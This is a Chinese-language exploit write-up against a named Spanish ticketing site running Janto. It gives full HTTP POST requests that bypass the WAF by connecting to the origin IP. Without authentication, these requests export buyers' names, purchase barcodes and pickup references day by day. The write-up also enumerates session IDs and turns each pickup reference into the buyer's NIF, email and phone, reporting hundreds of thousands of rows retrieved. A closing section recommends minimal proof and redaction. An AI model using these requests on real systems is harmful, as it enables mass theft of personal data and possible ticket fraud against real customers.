# Janto 票务 Gateway：InformeBarCodeXLS 匿名按日导出全平台历史购票人名单

目标形态：Janto 4.3r12（`/repositorios/repo43r12/public/cgi/Gateway.php`），前置 Imperva，
但真实源站是 AWS ALB，可用 `--resolve` 直连 ALB IP 绕过 WAF。

## 0) 前置条件

- 能直连 AWS ALB 源站 IP（本次实测 `54.195.220.254`），Host/SNI 仍为目标域名。
- 零 Cookie / 零 Bearer；只需 `Referer`、`Origin` 与站点同源。
- 客户端建议 `curl_cffi impersonate=chrome131` 或正常 Chrome UA。
- CGI 前缀随版本不同：先 `GET /janto/main.php`，在 HTML/JS 里 grep `repositorios/repo`
  取真实目录，不要硬编码 `repo43r12`。

## 1) 单发定性：指定历史 idSesion 导出该场次

```http
POST /repositorios/repo43r12/public/cgi/Gateway.php HTTP/1.1
Host: compraentradas.ibercaja.es
Content-Type: application/x-www-form-urlencoded
Referer: https://compraentradas.ibercaja.es/janto/main.php

Idioma=01&idIdioma=ES&IdTerminalWeb=1&instala=_IBERCAJA&conexiones=0&Nivel=InformeBarCodeXLS&fechaInicio=20000101000000&fechaFin=20351231240000&idSesion=0000000000058000&TipoOperativa=E
```

成功回显：

```
HTTP/1.1 200 OK
Content-Type: text/csv（或 application/octet-stream）

NombrePagador;FechaOperacion;PrecioFinalTotal;NombreConcesion;CodigoProcedencia;RefRecogida;Barcode
<购票人姓名>;...;<金额>;<场次名>;<渠道码>;<RefRecogida>;<条码>
...
```

本次实测 134 行。换成另一个无数据的历史 idSesion → `200 / 101B 仅表头`，
说明「空场次」与「有数据场次」可区分，不是统一拦截页。

## 2) 升级：不传 idSesion + 单日窗口 = 该日全平台所有场次

```http
POST /repositorios/repo43r12/public/cgi/Gateway.php HTTP/1.1
Host: compraentradas.ibercaja.es
Content-Type: application/x-www-form-urlencoded

Idioma=01&idIdioma=ES&IdTerminalWeb=1&instala=_IBERCAJA&conexiones=0&Nivel=InformeBarCodeXLS&fechaInicio=20240711000000&fechaFin=20240711235959&TipoOperativa=E
```

- 实测 `200 / 225,274B`，覆盖当日全部场次、全部订单行。
- 其它日期同样命中：2019-06-15 3.4KB、2023-09-27 55KB、2024-01-15 131KB、2026-11-09 240KB。
- 批量 2024-01-01..01-20（20 次请求）：`{"req":20,"ok":20,"rows":40186,"refs":16537,"denied":0}`。

窗口边界（重要判据）：

| 窗口 | 回显 |
|---|---|
| 同一天 | 200 + 正常 CSV |
| 跨 2 天 | 200 / 9B `XML error` |
| 跨一年 | 200 / 46B `Consulta demasiado extensa. Acote la búsqueda` |

后两者证明按日窗口是被服务端正常受理的业务查询，而不是误命中。

## 3) 历史场次 idSesion 号段枚举（可放大）

`idSesion` 是 16 位零填充自增序号。对号段循环执行第 1 步即可覆盖已结束场次
（不校验场次是否在售 / 是否在当前目录）。

实测：4,500 个 idSesion → 746 个返回数据、375,939 行、0 错误，约 5.3 req/s（8 线程 / 0.3s 间隔）。

## 4) RefRecogida → 完整买家 PII

取 CSV 第 6 列 `RefRecogida`：

```http
POST /repositorios/repo43r12/public/cgi/Gateway.php HTTP/1.1
Host: compraentradas.ibercaja.es
Content-Type: application/x-www-form-urlencoded

Idioma=01&idIdioma=ES&IdTerminalWeb=1&instala=_IBERCAJA&conexiones=0&Nivel=ADMBuscarOperaciones&RefOperacion=<RefRecogida>&nifPagador=&idSesion=
```

回显 `200` + JSON `Registro[0]`：`FechaSesion`、`IdSesion`、`InfoPago[0].EmailPagador`、
`NifPagador`、`TelefonoPagador` 等完整买家字段。历史数据仍在业务库中可直接换出。

## 5) 影响链

1. 单日窗口 → 全平台当日全国/全渠道订单行（姓名 + 取票引用 + 条码）。
2. 逐日循环 → 全历史购票人名单（2021、2023–2027 均命中）。
3. 每个 RefRecogida → NIF / 邮箱 / 手机 / 生日 / 地址。
4. 条码本身可能直接用于取票，形成实际业务损失。

## 6) 失败排查

| 现象 | 原因 |
|---|---|
| 8xxB，正文含 `_Incapsula_Resource` / incident | 走的是 Imperva 边缘，`--resolve` 没生效或 ALB IP 已变 |
| 200 只有表头 | 该 idSesion 无数据；或窗口不是同一天；或 `TipoOperativa` 不是 `E` |
| 200 正文 `XML error` | 窗口跨天 |
| `Consulta demasiado extensa. Acote la búsqueda` | 窗口过大，缩到单日 |
| 403 | 缺 `Referer`/`Origin`，或出口 IP 被站点级 deny |

## 7) 安全使用建议

- 只做最小证明：先 1 个 idSesion + 1 个单日窗口，统计行数即止，不要全量拖库。
- 客户姓名、NIF、邮箱、手机在取证材料中一律脱敏。